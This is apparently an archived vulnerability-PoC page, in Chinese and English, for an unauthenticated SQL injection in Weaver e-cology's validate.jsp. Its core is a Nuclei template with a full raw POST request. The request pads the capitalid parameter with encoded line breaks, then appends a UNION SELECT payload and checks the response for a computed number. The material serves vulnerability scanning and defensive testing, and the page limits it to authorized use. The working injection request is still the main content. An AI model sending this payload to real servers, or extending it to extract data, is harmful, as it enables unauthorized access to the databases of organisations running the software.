---
title: 'weaver-e-cology-validate-sqli: Weaver e-cology Validate.JSP - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver e-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-e-cology-validate-sqli.yaml
biupoc_url: https://poc.biu.life/ti/QaspaldjzjSr30x4uXIJScHmkYeulRg_6QvEKP3llOLPBxmOzd07PDeFf1-EiLHMWyX5WTsHVnNG6HowyIRlx5bkj17cD2ecWJIltIhv1xWg4gST
references:
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://s4e.io/tools/weaver-ecology-validate-jsp-sql-injection-scanner
- https://www.tenable.com/cve/CVE-2025-34038
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://app.opencve.io/cve/?vendor=weaver
- https://dev.to/sharon_42e16b8da44dabde6d/unauthenticated-sql-injection-found-in-weaver-e-cology-platform-jng
---

# weaver-e-cology-validate-sqli: Weaver e-cology Validate.JSP - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QaspaldjzjSr30x4uXIJScHmkYeulRg_6QvEKP3llOLPBxmOzd07PDeFf1-EiLHMWyX5WTsHVnNG6HowyIRlx5bkj17cD2ecWJIltIhv1xWg4gST) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver e-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

In the validate.jsp file of the Panwei e-cology OA system, the parameter capitalid is not strictly filtered, which can lead to SQL injection vulnerabilities. An attacker can use this vulnerability to remotely send carefully constructed SQL statements without authorization, thereby obtaining sensitive database information.

## PoC

```yaml
id: weaver-e-cology-validate-sqli

info:
  name: Weaver e-cology Validate.JSP - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    In the validate.jsp file of the Panwei e-cology OA system, the parameter capitalid is not strictly filtered, which can lead to SQL injection vulnerabilities. An attacker can use this vulnerability to remotely send carefully constructed SQL statements without authorization, thereby obtaining sensitive database information.
  classification:
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: ecology,weaver,sqli,vuln
variables:
  num1: "{{rand_int(40000, 44800)}}"
  num2: "{{rand_int(40000, 44800)}}"
  result: "{{to_number(num1)*to_number(num2)}}"

http:
  - raw:
      - |
        POST /cpt/manage/validate.jsp?sourcestring=validateNum HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        sourcestring=validateNum&capitalid=11%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0dunion+select+str({{num1}}*{{num2}})&capitalnum=-10

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "{{result}}"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205eb8024be4bf4b8f9737e359a800208db027ddca1a1a65b46b70e95962f6b1b8022100f8d8c26edb7cecbe7c3eddf321f3c84e39223952f5b9aac2056b8b3911039512:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-e-cology-validate-sqli-weaver-e-cology-validate-jsp-sql-injection.yaml`](../../pocs/2025/2025_weaver-e-cology-validate-sqli-weaver-e-cology-validate-jsp-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-e-cology-validate-sqli.yaml
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://s4e.io/tools/weaver-ecology-validate-jsp-sql-injection-scanner
- https://www.tenable.com/cve/CVE-2025-34038
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://app.opencve.io/cve/?vendor=weaver
- https://dev.to/sharon_42e16b8da44dabde6d/unauthenticated-sql-injection-found-in-weaver-e-cology-platform-jng
